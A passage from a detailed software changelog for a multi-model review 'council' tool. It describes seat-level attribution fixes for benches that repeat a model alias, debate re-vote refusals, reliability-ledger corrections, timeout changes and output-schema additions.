  moment *any* row in the group resolved that way, discarding the numbers of any other row in the
  *same* group whose seat did not resolve — so a MIXED group (one seated row, one not) read narrower
  than a group with NO seat information at all, which fell straight to the honest alias-mean
  fallback. The seat lookup now wins only when *every* row in the group resolves
  (`ids.length > 0 && ids.every(id => id && sc.has(id))`); anything short of that — one row unseated,
  one seated to an id the table doesn't hold, or an empty group — falls through to the same
  alias-mean fallback a fully-unseated group already used. A mixed group now reads identically to a
  fully-unseated one.
  ⚠️ Fixing the row-count side of this also moves `streetCred[]` row *order* on an ordinary engine
  bench that repeats a non-adjacent alias — a real, disclosed, accepted behaviour change, not a
  malformed-input-only one. See the street-cred entry under **Changed**, below, for the measurement.

- **A debate re-vote the engine cannot attribute to a bench seat is now refused and announced,
  instead of silently inventing a voter.** On a bench that repeats an alias, a re-vote leg that
  matched no seat on its wave's roster fell back to keying on the bare alias — which matches none of
  the seat-attributed adjudications already on record — so the round **appended a brand-new
  adjudication row** rather than replacing one. Two things went wrong at once: the judge's paid
  re-vote was discarded and its stale provisional verdict stood, *and* a phantom voter corresponding
  to no bench position was counted beside it. Measured end to end on a twin bench, on a finding with
  two eligible judges: **three votes**, basis `{a:2, d:1}`, tier **Confirmed**. Those counts feed
  the tally and the verdict, so this was a correctness defect in the basis, not a rendering blemish.
  Now such a leg's votes are **withheld** and the refusal is announced on the **`seat-unbound`**
  channel — the same channel a Stage-1 leg that matches no seat already uses. The same fixture
  now yields **two** adjudications, no seat-less row, basis `{a:1, d:1}`, tier **Contested**, and one
  degrade note naming the leg and the wave.
  ⚠️ **A refusal degrades the run, so an otherwise-clean run exits 2** — exactly as an
  unattributable Stage-1 leg already made it. That is the announcement working, not a new failure
  mode: nothing crashes and every artifact is still written.
  **The leg itself is untouched.** It ran and it cost money, so it still contributes its `runStats`
  row, its `revote-<model>.md` and its `conformance`; only the parsed votes are withheld.
  `debate.json` gains no "refused" row, so on such a run `revoteJudges` and `revoteApplied` will
  visibly disagree — the degrade note is what explains the difference.
  **The refusal is surgical, not a blanket revert.** On the same wave a twin whose leg *did* bind
  still has its re-vote applied. A bench with no repeated alias is unaffected in every case: a seat
  id there *is* its alias, so the key still joins and the vote still lands, byte-for-byte as before.
  ⚠️ **The refusal first shipped one case short, and that case is now closed too.** The original
  guard also published a leg that had *bound* to a roster slot, on the reasoning that a bound leg is
  an accounted-for leg. It is not: a leg is matched to a slot by its task id alone, with no check
  that its model name is one the wave asked for. A re-vote leg carrying a **foreign** model name
  could therefore land in a slot, be published under that foreign name, and invent exactly the
  phantom voter this entry is about — the defect surviving through the guard meant to close it. On
  the fixture that reproduces it: the finding went from two votes to **three**, the extra one
  attributed to a model that never sat on the bench, while the seat it displaced kept its stale
  verdict. That arm is now **deleted**: a re-vote is published only when its key names a judge the
  wave actually launched. The one shape the arm existed to protect — a judge left unseated by an
  earlier stage — is unaffected, because such a judge is still one the wave launched.
  ⚠️ **The announcement's wording changed with it.** It used to say the leg "matches no seat on
  that wave's roster" and explain the refusal as "it bound to no roster slot, and its judge alias
  '…' names no seat there either". Both are false for exactly the case just described, since that
  leg *did* match a slot. `what` and `why` now state the one condition — the leg's join key names
  none of the judges that wave launched — and `effect` no longer presumes a judge the refusal
  denies: it reads *"the re-vote was NOT applied; the provisional verdict stands"*. The channel and
  the machine-readable field names are unchanged; a leg reporting no model name at all now reads
  `unknown` in `judge` and `key` rather than dropping the key from the record's JSON.
  ⚠️ **Not reachable from the production launcher today** — the wave launches only the aliases its
  own judge list names, so every real leg comes back keyed to a judge that wave launched. This is a
  latent-correctness fix rather than a live regression, reachable through a resumed or
  hand-assembled run.
  The companion change is documentation only: `applyDebate`'s docblock now states what an omitted
  `aliasOf` projection does — it leaves the raw seat key in the alias-space `judge` field. No caller
  in this package omits it, the package's `exports` map blocks a deep require from outside, and the
  parameter was deliberately **not** made required.
- **Four object-literal lookup tables on the council document path no longer resolve
  `Object.prototype`'s own keys.** A verdict, action, or vote string of `toString`, `__proto__`,
  `constructor`, or `valueOf` used to resolve an inherited function instead of `undefined` when read
  as a lookup key — silently corrupting or discarding data instead of falling through the guard
  meant to catch an unrecognized value. Fixed at the table itself (`__proto__: null`, or
  `Object.create(null)` for the one write-site accumulator), not at each consumer, so no future
  caller can reintroduce the hole by forgetting a guard.
  Three of the four are reachable today. `tally.js`'s `VERDICTS`: an unknown verdict used to serialize
  `basis["function toString() { [native code] }"] = NaN` as `null` in both `tally.json` and
  `verdict.json` — reachable on the CLI path only, since the MCP schema's `adjudications[].verdict`
  is `z.enum(['agree','dispute','neutral'])` and rejects the value before `tally()` ever runs.
  `street-cred.js`'s `perJudgeRank`: a judge or seat id of `__proto__` silently lost its rank to the
  inherited setter instead of being recorded as an own key — reachable on **both** the CLI and MCP
  paths, since neither `judge` nor `seat` there carries any value constraint. `report.js`'s `SYMBOL` (the vote
  glyph read by all three matrix renderers) is reachable on **both** paths too — the CLI path
  (`council report`/`council verdict --render`, raw `JSON.parse`) and a second, independent MCP
  tool, `amicus_verdict`, whose `record: z.record(z.any())` input is wholly unvalidated because that
  tool never calls `tally()` and so never meets the `z.enum` guarding `VERDICTS`. With `render: true`,
  `amicus_verdict` feeds that record straight into `buildReport()`, so an adjudication `verdict` of
  `toString` used to render the literal `function toString() { [native code] }` into `report.html`.
  Only one of the four closes a latent hole rather than a live one. `debate.js`'s `PAST_TENSE`
  guards an `action` key that a separate, pre-existing allowlist (`parse-stage2.js`'s
  `parseDebateDefense`) already normalizes to the literal `'no-response'` before this table is ever
  consulted by a real defense response — the two guards are independent and each is individually
  sufficient, confirmed by two tests that go red only when both guards are removed at once. This
  closes a hole behind an allowlist that already covers it, not a bug a real run could hit today.
  ⚠️ **Not a rendering fix.** `report.js`'s three renderers already disagreed on how they display any
  unrecognized verdict, `Object.prototype` key or not — `report-md.js` and `report-html.js` both
  print the literal string `undefined`, and the Workspace's `matrix-model.js` prints `?`. That
  disagreement pre-dates this change and is unchanged by it; reconciling the three is a
  rendering-contract decision, filed separately.
- **The second-opinion skill's own documentation defined the wrong tier for a lone corroborating
  peer, which could make Claude mis-present a finding while running the skill.** `tally.js ::
  assignTier` returns **Confirmed** (`confidence: thin`) for a finding with one peer agreement and
  no disputes (`a=1, d=0`) — verified by execution across ten boundary `(a,d)` pairs, not read off
  the source. `skills/second-opinion/SKILL.md` stated the opposite in two places: its formal
  Singleton definition (`d = 0` and `a < 2`) and a separate prose paraphrase ("at most one
  endorsement, no pushback") both classified that same cell as Singleton instead of Confirmed.
  `skills/second-opinion/COUNCIL-DESIGN.md`'s cascade table carried the same error in its Singleton
  row and, found while fixing it, its Confirmed row was independently incomplete — it never listed
  the `a=1, d=0` case at all, so the Singleton row's `else` swept that cell up, which is exactly how
  it landed in the wrong tier. Both files now put the lone corroborating peer in Confirmed and
  reserve Singleton for `a = 0` and `d = 0`, matching `assignTier` and `docs/council.md`'s cascade
  table, which was already correct and is unchanged. ⚠️ **The formal definitions are fixed; the
  Stage-4 presentation headings are not.** Both files still gloss the consensus tier as "(≥ 2 peer
  agreements, agrees dominate)" at the heading that drives how Claude presents findings, which omits
  the lone-peer case — filed separately, not closed here.
- **A headless leg with no output, reasoning, or tool calls could be killed by the no-output
  backstop before a normal-speed model finished its first turn.** The default window was 120
  seconds; CI carried a `300000` override because the default was too low, which is itself evidence
  the default was wrong rather than merely conservative. `DEFAULT_NO_OUTPUT_BACKSTOP_MS` is now
  `300000`, and the now-redundant CI override plus its explanatory comment are deleted from
  `council-review.yml`. The owner's separate `900000` override, held locally, is untouched — no such
  setting exists anywhere in the tracked tree.
  ⚠️ **The retry path doubles this window**, so a Stage-1 retry now waits up to 600 s (was 240 s)
  before its own backstop fires, clamped to the leg timeout. `docs/configuration.md`,
  `docs/troubleshooting.md`, `docs/usage.md` and `src/sidecar/models-probe.js`'s docblocks were
  corrected in the same change, as were the tests that asserted the old numbers.
  ⚠️ **The 600 s worst case is a deliberate trade, not an oversight**, and it is arithmetic:
  `min(2 × 300000, 900000) = 600000`, so the 15-minute leg-timeout clamp does **not** bind and the
  failure CLASS stays `NO_OUTPUT_BACKSTOP` rather than degrading into an ordinary timeout.
  Worst-case silent-leg latency on a retry is therefore 10 minutes. That is the price of
  accommodating models that legitimately take minutes to first token; the alternative is killing
  slow-but-healthy legs.
- **The live-probe docs no longer claim a fired backstop proves the endpoint accepted the
  request.** A `NO_OUTPUT_BACKSTOP` shows only that no output, reasoning or tool call arrived in
  the window — a stalled gateway or a dropped connection fires it just as readily.
  `accepted-but-silent` is the classification's NAME, not a fact about the endpoint. Corrected in
  `docs/usage.md` **and** in `src/sidecar/models-probe.js`'s docblock, which stated the same thing.
  ⚠️ Pre-existing wording in both places; this release did not introduce it.
- **Findings in the reliability ledger are now attributed to the seat that actually raised them,
  instead of being concentrated onto one row per alias.** On a twin bench whose two seats resolve
  to different executables, the ledger used to hand *every* finding raised by that alias to the
  first of its two rows, leaving the second reading zero raised findings and a null confirm rate
  regardless of what that seat actually did. Each finding is now credited to the pair group whose
  own reliability data carries the seat that raised it; a finding that cannot be resolved to a
  specific seat (no seat information at all, or a seat that matches no group's own data) still
  concentrates on the first row, exactly as before. The row set itself is unchanged — a run that
  never repeats a model alias is byte-identical.
- **`findings[].location` and `findings[].claim` submitted through the `amicus_council_tally` MCP
  tool now survive into `tally.json`.** The tool's findings schema silently stripped a
  hand-assembled finding's `location` before tally ever ran it; separately, tally's own output
  step was dropping both `location` and `claim` regardless of what validation let through, on the
  command-line path too. Both are fixed together. ⚠️ This closes the gap as far as `tally.json` —
  neither field is forwarded further, into `verdict.json`; that remains a separate, filed,
  undecided change.
- **A headless leg's run document now carries its real OpenCode session id instead of always
  `null`.** The field was already promised by the run schema and already set on the interactive
  path, but the headless path never assigned it, so every headless leg — the common case — carried
  a null session id no matter how the leg actually went. It is now set on both normal outcomes and,
  measured rather than assumed, on the exception path too, including the specific case where no
  session was ever created. A leg's on-disk record now carries the id the same way it already
  carries its status and usage figures, so a session-less leg's record is unaffected. Piece 1 of a
  larger, multi-piece fix — reading and resolving session ids from provider logs is separate,
  future work.

- **The chair packet now names seats on a bench that repeats a model alias, so the chair can
  finally tell two same-model reviewers apart.** `chair-packet.md` is the one artifact a paid chair
  reads as authoritative, and every identity its three review/ranking/adjudication blocks wrote was
  alias-space — the review header printing the leg's reported model input, which can be a resolved
  id. On a bench running the same model twice, that made the packet internally unreconcilable: the
  chair was handed a deterministic tier count of one `Confirmed` — a count that only makes sense if
  two different reviewers agreed — beside two adjudication lines both reading `deepseek:`, with
  nothing anywhere in the document able to say which was which. The report's adjudication matrix and
  the Workspace's had already moved to seat identity, so the human-facing artifact and the
  model-facing one disagreed.
  All three identity-bearing blocks now resolve the seat: the **review headers**
  (`--- Review by deepseek#2 ---`), the **peer-rankings** block — both the judge it is keyed by and
  the ranked names inside it — and the **adjudication** lines. The ranked names are matched
  position by position, so a tie stays a tie and any name the run could not resolve to a seat keeps
  its alias rather than turning into a blank.
  ⚠️ **On every bench that does not repeat an alias the packet is byte-identical** — by
  construction, because the seat is absent wherever it would equal the alias, and pinned by a
  whole-string equality test on a unique-alias bench. The review header needed more care: the
  name it prints is the model input a leg reported, which can be the fully resolved model id even
  when nothing about the bench is ambiguous, so the seat is deliberately **withheld** there unless
  it actually differs — rather than assumed to be identical. A `claude` review block still reads
  `--- Review by claude ---`: Claude's review carries no seat and is deliberately left alone.
  This changes what the chair reads, which can change what it concludes, on twin benches only.

### Changed

- **A `--council` preset member with stray whitespace now runs instead of being silently dropped.**
  `classifyCouncilMembers` (`src/utils/config.js`) trims each preset member **before** it is looked
  up. The two spellings hit **different** gates: a padded **alias** (`"gpt "`) now reaches the alias
  table clean, and a padded **full id** (`"openai/gpt-5 "`) now reaches the **model-catalog** lookup
  clean — a full id short-circuits on `member.includes('/')` and never touches the alias table at
  all. `--models` already
  trimmed on both of its spellings (`sidecar/fanout-validate.js :: parseModelsList`,
  `cli-council-run-bench.js :: parseList`), so the same stray space was benign on one flag and fatal
  on the other: on `--council` it turned a typo into a dropped member and a **degraded exit (2)** —
  `run.js`'s `dropped-members` note says so verbatim (*"the bench is smaller than the preset
  requested; the run will exit degraded (2)"*).
  ⚠️ **Which presets does this actually affect? Only hand-edited ones — stated plainly rather
  than left to be discovered.** `amicus council save` already trimmed on the way IN
  (`council/presets-cli.js:34`), and the only other writer of `councils` in the config (the seeded
  `free` council) builds its members from alias keys, which cannot carry padding. So a
  whitespace-padded member reaches `config.json` only if you edited that file by hand — which is
  exactly the case that used to fail, silently and fatally, while the same typo on `--models` was
  harmless.
  ⚠️ **The dominant effect is RESURRECTION, not de-duplication: a member that is dropped today
  starts RUNNING, which is a new paid leg.** Measured over the six shapes a padded member can take
  (the configured `members` × whether the model-catalog cache is populated). **All six change:**

  | `members` | catalog | BEFORE | AFTER |
  |---|---|---|---|
  | `['openai/gpt-5 ', 'openai/gpt-5']` | present | `["openai/gpt-5"]`, 1 dropped | `["openai/gpt-5","openai/gpt-5"]` |
  | `['openai/gpt-5 ', 'openai/gpt-5']` | empty | `["openai/gpt-5 ","openai/gpt-5"]` | `["openai/gpt-5","openai/gpt-5"]` |
  | `['openai/gpt-5 ']` | present | **`[]` — nothing runs** | `["openai/gpt-5"]` |
  | `['openai/gpt-5 ']` | empty | `["openai/gpt-5 "]` | `["openai/gpt-5"]` |
  | `['gpt ']` | empty | **`[]` — nothing runs** | `["gpt"]` |
  | `['gpt ', 'gpt']` | empty | `["gpt"]`, 1 dropped | `["gpt","gpt"]` |

  Counting the LENGTH of the resulting bench: **four of the six gain a leg that was not launched
  before** (rows 1, 3, 5, 6), and **two of those four go from an empty bench to a running one**
  (rows 3 and 5). Rows 2 and 4 keep their leg count and change the string that is launched. Only
  row 2 is the twin-merge this was originally filed as.
  ⚠️ **Knock-on — a padded preset becomes a REAL twin bench**, so `seats.js :: buildSeats` mints
  `alias#N` and every seat-keyed behaviour in this release switches on for it. Proved from the
  artifacts rather than from `buildSeats`: `meta.seats` is `['gemini#1','gemini#2']`, the run writes
  `review-gemini-1.md`/`review-gemini-2.md` and `judge-gemini-1.md`/`judge-gemini-2.md`, and
  `review-gemini.md` is **absent** — against a control with the same padding and no collision, which
  emits no `seats` key at all. **Artifact filenames change**, which matters to anything scripted
  against them.
  - `models` carries the **trimmed** value; `dropped` and `droppedMembers` keep the member **raw**,
    byte-for-byte as configured, so the offending string is still findable in your own config.
  - An all-whitespace member trims to `''`, which no alias names, so it is dropped exactly as before
    — measured identical either side of the change.
  - **Street-cred rows in `council report`'s output are now labelled `seat || model`**, in both
    renderers (`report-md.js :: renderMd`, `report-html.js :: renderHtml`). On a twin bench the two
    rows read `gemini#1` / `gemini#2` instead of `gemini` twice with different numbers under one
    identical name — which is what a padded preset now produces. A bench with no repeated alias is
    byte-identical. ⚠️ **The Council Workspace's street-cred table still labels
    from the model alias**, so on a twin bench the report and the Workspace now disagree there —
    filed, not fixed; recorded in `docs/council.md`.

- **The reliability ledger now records one row per (model, resolved executable) pair, not one per
  bench slot.** Previously the row-building join was keyed by council alias and last-wins, so any
  bench where one executable served more than one seat wrote something untrue into an append-only
  file that is never migrated. Fixed: an alias whose seats resolved to *different* executables now
  records both, instead of recording the last one twice and erasing the other; a mixed live/dead
  twin keeps the live leg's `resolvedModel` and `conformance` instead of inheriting the dead seat's;
  a twin whose seats shared one executable writes **one** row instead of two byte-identical ones;
  and a run's `findingsRaised` finally sums correctly across its rows. A chair that is also a bench
  seat writes one row when its chair leg and seat leg resolved to the same executable, and **two**
  when they resolved to different ones — where previously the chair leg's resolution overwrote the
  seat leg's. Row for row and in order, the ledger is unchanged only for benches whose aliases are
  **distinct** *and* where **no alias contributed more than one joinable `runStats` row** — both
  clauses are load-bearing, and a chair-on-bench run fails the second one even when it passes the
  first (see the merged-row entry below).
- **`runs` in `amicus council stats` counts distinct council runs, not ledger rows.** One run on
  `--models a,a` reported `runs: 2`; so did `--models gpt-5,openai/gpt-5` when both resolved to the
  same executable. `runs` (and the `low-N` flag that follows it) now counts distinct `meta.runId`
  values, retroactively for pre-existing history. Two consequences worth knowing: re-running
  `amicus council tally input.json` without `--no-ledger` no longer double-counts `runs`, because a
  re-tally of the same input carries the same `meta.runId` (it still appends a duplicate set of
  rows, which **doubles the conformance histogram** — a tally, not an average. It does *not* move
  the lifetime averages: a duplicated set of rows has the same mean as the original, measured
  `avgStreetCredPeersOnly: 1.5` before and after a second append), and a harness that writes a
  **constant** `runId` across genuinely different runs will pin that group at `runs: 1` forever. An
  empty-string or numeric `runId` is not treated as an identity — each such row counts individually.
- **⚠️ The ledger-promoted fallback chair can change on existing history.** When the requested chair
  fails twice, `amicus council run` promotes the best-street-cred non-bench model from the ledger.
  Correcting the ledger's model of history re-ranks it, so on a ledger that already contains any
  bench where one executable served more than one seat, the promoted chair can differ from what the
  same history would have promoted before. Two independent randomised sweeps put this in the low
  tens of percent of such ledgers, but neither harness ships here, so treat the shape — not a rate —
  as the claim. Three causes, each with a deterministic case pinned in `tests/council/ledger.test.js`:
  the join fix moving which group wins, the emission-order change moving which alias is launched
  (the `gpt-5, openai/gpt-5, gpt-5` bench flips the launched name from the alias to the raw
  executable id if the anchor is wrong), and the `runs` change. The old values were derived from
  erased and double-counted rows; the new ones are not "wrong differently", but they are different. Related: `avgStreetCredPeersOnly`, `lifetimeConfirmRate`
  and `lifetimeFactErrorRate` move too — each is a mean over a group's rows, and dropping a
  duplicate row moves a mean whenever the group's remaining rows disagree (on
  `--models gpt-5,openai/gpt-5,gpt-5` all resolving to one executable, `avgStreetCredPeersOnly`
  goes 1.333 → 1.5). The conformance histogram moves for the same reason, but it is a **tally**,
  not an average — nothing divides it; it simply counts one row fewer.
- **⚠️ The fallback chair can also go from promoted to absent** — rarer than the re-ranking above,
  and pinned as a shape rather than a rate. Chair promotion excludes any aggregate whose key or
  aliases appear on the bench; now that an executable legitimately carries every alias that really resolved to it, a bench
  containing one of those aliases excludes the whole group. That is the exclusion working correctly
  on newly-accurate data, but the visible outcome is a run that gives up on the chair, writes
  `overallVerdict: null` and exits 2 where it previously synthesised a verdict.
- **Merged rows report the worst conformance and any chair flag.** When one executable served
  several of a bench's seats, the resulting single row records the **worst** `conformance` of them
  (a seat that came back `unstructured` is no longer recorded as `clean`) and `wasChair: true` if
  **any** of them chaired. `role` still takes the last contributing row's value, scoped to that same
  (model, executable) pair. ⚠️ This is reachable
  from plain `amicus council tally` input, not only the engine: the documented shape puts the chair
  on the bench, so a hand-assembled record that also carries a `role: 'chair'` row hits it — a chair
  whose seat row was `unstructured` now reads `unstructured`
  where it previously read the chair leg's `clean`. Conversely, on an alias whose seats resolved
  *differently*, `wasChair` no longer propagates to the seat row that did not chair.
  **Later in the same release, both `role` and `conformance` stopped counting a chair-synthesis leg
  at all, while the pair also holds a bench leg** — a chair leg is a different contract from a bench
  review (prose plus a verdict line, not findings JSON), so a seat's recorded role and conformance no
  longer depend on whether that model also happened to chair. `wasChair` is untouched: still
  any-wins over the pair's whole row set, chair leg included. Consequence, disclosed rather than
  repaired: the worked example above still holds in the direction shown (bench `unstructured` + chair
  `clean` → `unstructured`), but its reverse no longer does — bench `clean` + chair `unstructured`
  now reads `clean`, so a broken chair synthesis by a model that also sits on the bench can vanish
  from `amicus council stats`'s lifetime conformance histogram; only `wasChair: true` still shows
  that it chaired. A pair of chair legs only, with no bench leg to prefer, is unaffected.
- **A mixed live/dead twin now shows an extra permanent line in `amicus council stats`** — the
  executable-keyed group plus a `legacy` alias-keyed one for the leg-less seat, where there was
  previously one line. The legacy line accrues `runs`, clears `low-N` at three runs, and carries
  zero findings. Its street cred is no longer borrowed from its live twin: street cred is seat-keyed
  now (see below), and a seat that never ran a leg never appears in any judge's ranking, so its own
  seat-keyed row resolves both numbers to `null` instead of adopting its live twin's — so the legacy
  line can no longer outrank the executable it routes to for the fallback chair (that promotion
  excludes any group whose average street cred is not a number).
- **Council seats are validated before any paid leg.** `amicus council run` now refuses to start
  when `--critic` names a model that is not on the bench, when `--critic <alias>` is ambiguous
  because that alias occupies more than one bench seat (remove the duplicate entry, or use two
  distinct aliases), or when two bench entries would write the same `review-<name>.md` **because one
  of them is a disambiguated `alias#N` seat** (e.g. `--models deepseek,deepseek,deepseek-2`). A
  collision between two distinct aliases that merely sanitize alike (`vendor/a` vs `vendor?a`) still
  starts, still runs, and is surfaced by the run-integrity banner instead. The off-bench critic was
  already rejected by the CLI and MCP handlers; the engine now guards it too, closing the gap for
  in-process `require()` callers of `runCouncil`, where it previously launched a leg the run's own
  model roster never mentioned. Bench **shape** is unaffected for benches whose aliases are distinct
  and contain no `#`; the critic guards apply to any bench.
- **`--critic` together with `--lenses` is now refused before any paid leg.** The same pre-spend
  seat validation now rejects passing both flags at once, closing the same in-process-caller gap:
  both the CLI and MCP handlers already rejected this pair, so callers going through either see no
  change. Only a direct in-process `require()` call passing both flags is newly refused.
- **`--lenses` now assigns lenses by seat, not by first-matching alias.** Under `--lenses`, a bench
  that repeats an alias now gives each seat its own lens: `--models a,a --lenses risk,cost`
  previously gave both seats `lens:risk`, because the role lookup resolved a seat by
  `o.models.indexOf(alias)`, which always returns the first twin's index. It now resolves by seat
  position, so the second twin correctly gets `lens:cost`. Benches with no repeated alias are
  unaffected.
- **A seat whose leg never came back is no longer silent.** Previously a partial wave return —
  some legs launched, one seat's result never arrived — dropped that seat with no note, no row,
  and exit 0. It is now retried once, like any other Stage-1 loss (costing one extra retry leg),
  and — only if the retry does not recover it — announced on the new `seat-unbound` degrade
  channel, so the run now exits 2 instead of silently reporting success.
- **A bench that repeats an alias now retries and files both dead seats, not one.** Where two
  seats sharing an alias both die, the run now produces two retry legs, two heals, and two review
  files instead of collapsing to a single retry and a single clobbered file. Reviews are written
  per seat as `review-<seat>.md` (e.g. `review-deepseek-1.md` / `review-deepseek-2.md`).
- **Cross-review and the debate round are now bound to seats too — and a bench that repeats an
  alias pays for more legs because of it.** Stage-2 judging writes `judge-<seat>.md`, and a
  `--debate` round writes `rebuttal-<seat>.md` and `revote-<seat>.md`, so two seats sharing an
  alias no longer overwrite each other's file. The extra cost is **up to two** billed legs per
  duplicated pair per debate round, and the increase has two independent halves: the defense wave
  now launches one solo per raising **seat** where it previously launched one per raising alias,
  and the re-vote wave launches one leg per disputing **seat** where it previously launched one
  per disputing alias. Either extra leg can draw its own bounded repair solo, so the worst case is
  four. `run.json`'s `debate` summary counts the re-vote half (`revoteJudges` rises accordingly)
  and has **no counter for the defense half**, so read this entry rather than that object when
  estimating what a duplicate bench costs. A bench whose aliases are all distinct launches exactly
  the legs it did before and writes exactly the filenames it did before.
  ⚠️ **That "up to four" bound is superseded later in this release, and it is now a floor rather
  than a ceiling.** It was computed against a debate round that *already existed* and merely gained
  legs. The seat-aware peer filter below moves findings into and out of `Contested`/`Disputed`,
  which is exactly what `nothingToDebate` counts — so on a bench that repeats an alias the debate
  round can now **come into existence on a run that previously skipped it entirely**, taking a run
  from **zero** billed debate legs to two-to-four. See "the seat-aware peer filter changes what is
  paid for" below for the measured shape and the exit-code consequence. Benches with no repeated
  alias are still unaffected.
- **A duplicated seat's re-vote is no longer silently dropped.** Two defects, both live before
  this release, combined to lose it: the disputing-judge list de-duplicated by alias, so two seats
  that both disputed a finding got **one** re-vote leg between them; and that re-vote was then
  matched to an adjudication by alias, so it replaced whichever of the two rows came first and
  left the other standing. Disputing seats are now de-duplicated by seat, and the replacement
  joins on the seat, so each seat re-votes for itself and each seat's own verdict is the one
  replaced.
- **A judge's Stage-2 conformance no longer overwrites its twin's.** The merge of each judge's
  conformance back onto its reviewing seat was keyed on the alias, so a bench that repeats one
  collapsed both seats onto a single entry and the last judge's conformance won for both. The
  merge is now seat-keyed, falling back to the alias for a judge leg that bound to no seat.
- **A re-vote repair for a model whose alias contains `/` no longer nests its session directory
  three levels deep.** The repair leg's wave id embedded the alias verbatim, so
  `openrouter/deepseek/deepseek-chat` produced
  `.claude/amicus_sessions/<runId>-rv-openrouter/deepseek/deepseek-chatr` instead of one directory.
  The id is now filename-sanitized. This one was never about duplicate benches — it fired for any
  alias containing a path separator whose re-vote needed a repair.
- **A Stage-2 wave that loses or cannot attribute a judge leg now exits 2 instead of 0.** Stage 2
  binds its judge legs to seats. A returned leg matching no roster slot is announced on the
  `seat-unbound` degrade channel; so is each seat that a short-returning wave never accounted for
  — but only when that wave returned at least one leg *and* produced no unattributable one, because
  an orphan already names the same failure, and a wave that returned nothing at all is announced
  on the louder `thin-cross-review` channel instead. Whichever branch fires, the run now exits
  degraded (2) where it previously exited 0 as long as at least two judges still parsed.
  Symmetric with the Stage-1 change above.
- **`debate.json` changes key space on a bench that repeats an alias — and only there.**
  `findings[].raiser` is now the raising **seat's** id, and each `revotes[]` row keeps its
  alias-valued `judge` and gains a `seat` field only when the two differ. The chair addendum's
  `priorVerdicts` and `revotes` maps are keyed seat-side to match, so they still agree line for
  line. `tally-input.json` and `tally.json` gain `meta.seats` (the run's seat table, `{id, alias,
  role, lens, position}` per bench seat), `adjudications[].seat`, `findings[].raiserSeat` and
  `runStats[].seat` — each emitted only when the seat id differs from the alias — plus
  `findings[].sameModelCorroboration`, emitted only when it is true, which likewise requires a
  repeated alias. On a `--debate` run `tally-provisional.json` carries `meta.seats` too.
  `verdict.json` gains the matching set: a top-level `seats` table beside `seatLoss`, plus
  `findings[].raiserSeat` and `findings[].sameModelCorroboration` (`adjudications[].seat` and
  `runStats[].seat` arrive without a verdict-side change — both arrays are carried through by
  reference). A reader holding **just the verdict** can now tell which of two same-alias seats
  raised a finding, and can resolve every `alias#N` id in the document against its own seat
  table. On a bench with no repeated alias every seat id **is** its alias, so none of
  these documents changes shape at all there — with one narrow exception, of *value* rather than
  shape: the re-vote **repair** leg's wave id is now filename-sanitized (the `/`-nesting fix
  above), so a unique-alias bench whose alias contains a character sanitization rewrites *and*
  whose re-vote actually needed a repair records a different id for that one leg in `run.json`'s
  `stages[].waveIds` and in the matching `runStats` row of `tally-input.json`, `tally.json` **and
  `verdict.json`** — the verdict carries the tally's `runStats` array through by reference, so it
  shows the changed id too. No other leg, and no bench whose aliases are already filename-safe, is
  affected.
- **Known limitation: a partial-return seat loss is recorded in `run.json` but not yet reflected
  in `verdict.json`.** The loss lands in `stage.deadWaves` (as a `partial` entry) and in
  `degrades[]` (on the new `seat-unbound` channel above), and the run exits 2 — but
  `verdict.json`'s `seatLoss.deadBenchSeats` does not name the seat, because `verdict.js`'s
  `deriveSeatLoss` filters `degrades[]` down to the `dead-wave`/`dead-leg` channels only, and a
  `seat-unbound` loss matches neither. The seat is not silently dropped from the run's own
  record, only from the summary readers usually check first. **Still open at the end of this
  release.** The seat work later in this stack gave `verdict.json` a seat *table* and seat-stamped
  findings and `runStats` rows, but it did not touch `deriveSeatLoss`'s channel filter, so
  `seatLoss.deadBenchSeats` still does not name a `seat-unbound` loss. Closing it is filed, not
  scheduled here.
- **The Council Workspace now opens per-seat artifacts on a bench that repeats an alias.** The
  allowlist is built from `run.seats` rather than a de-duplicated bench, so
  `--models deepseek,deepseek,gemini` lists `review-deepseek-1.md` / `-2.md`, the matching `judge-`
  files, and — on a `--debate` run — the `rebuttal-`/`revote-` pair, instead of a
  `review-deepseek.md` that bench never writes. Previously neither twin file was reachable, in every
  artifact family the run wrote.
  ⚠️ **Two distinct aliases that sanitize to the same name are still one physical file.** On
  `--models "vendor/a,vendor?a,vendor/a"` the allowlist attributes `review-vendor-a.md` to the
  sorted-first alias while the file may physically hold the other's review — a misattribution rather
  than a refusal, and the run-integrity banner says so.
  A file an *orphaned* leg wrote under its alias stays readable but is attributed to no seat:
  `run.json` cannot say which seat produced it, and guessing is the silent mis-attribution the
  seat spine exists to prevent. Where such a name collides with another seat's own artifact, the
  run-integrity banner says so — and only the artifact *kinds* that orphan could actually have
  written lose their attribution. A leg that orphaned in the cross-review wave costs the colliding
  seat its `judge-` file and not its `review-`, because that leg's own review landed under a seat
  name; a leg that orphaned in Stage 1 costs it both, because a Stage-1 orphan is re-admitted to
  the cross-review under a placeholder and writes an alias-named judge file too. The list of
  readable names is not narrowed either way: a name is dropped from *attribution*, never from the
  allowlist. Benches whose aliases are all distinct are byte-for-byte unaffected — every name they
  write is on the list, and the list is unchanged.
- **The Council Workspace's seats panel now shows one live row per seat on a bench that repeats
  an alias, instead of one usable row beside a frozen ghost.** The terminal seat rows were keyed
  on `alias:role`, so two seats of one alias collided. The panel rendered both rows on its first
  repaint and then **froze the first one permanently**: every later repaint resolved the shared
  key to the *last* row, so both seats wrote into it while the first was never matched again and
  never removed. What you saw was a stale row that stopped at its first-tick values, beside a row
  flickering between two seats' data — with no error, no banner, and no indication either was
  wrong. Rows are now keyed on the seat, which the tally already recorded and which the run
  detail already carried. Benches whose aliases are all distinct render identically: the seat is
  only recorded when it differs from the alias, so every row resolves to the same seat it did
  before. (The row's internal DOM key changed encoding in the same change; nothing user-visible
  reads it.)
- **The "↻ retried once" badge now marks the seat that was actually retried, not every seat
  sharing its alias — where the run records enough to tell them apart.** ⚠️ **It cannot always
  tell.** Every dead arm now records a seat id where the run could bind one: a leg-origin retry
  carries `firstFailure.seatId`, a retry wave that died wholesale carries its own `seatId`, and a
  wave-origin loss carries a `seats[]` array index-parallel with `models[]`. What is still
  alias-only is a slot the producer could not identify at all, plus the two arms that route to the
  `seat-unbound` channel, which this surface has never read. **When only an alias is recorded,
  every seat sharing that alias is badged.** That is deliberate: the record does not say which seat failed, so nothing downstream
  can attribute it, and a badge one seat too wide is visible and self-correcting where a missing
  badge would be silent. Marking the seat exactly would need the producer to stamp the seat id on
  every channel — a change with its own blast radius, filed rather than smuggled in here.
- **⚠️ The peers-only filter now excludes the raiser by SEAT, so findings on a bench that repeats
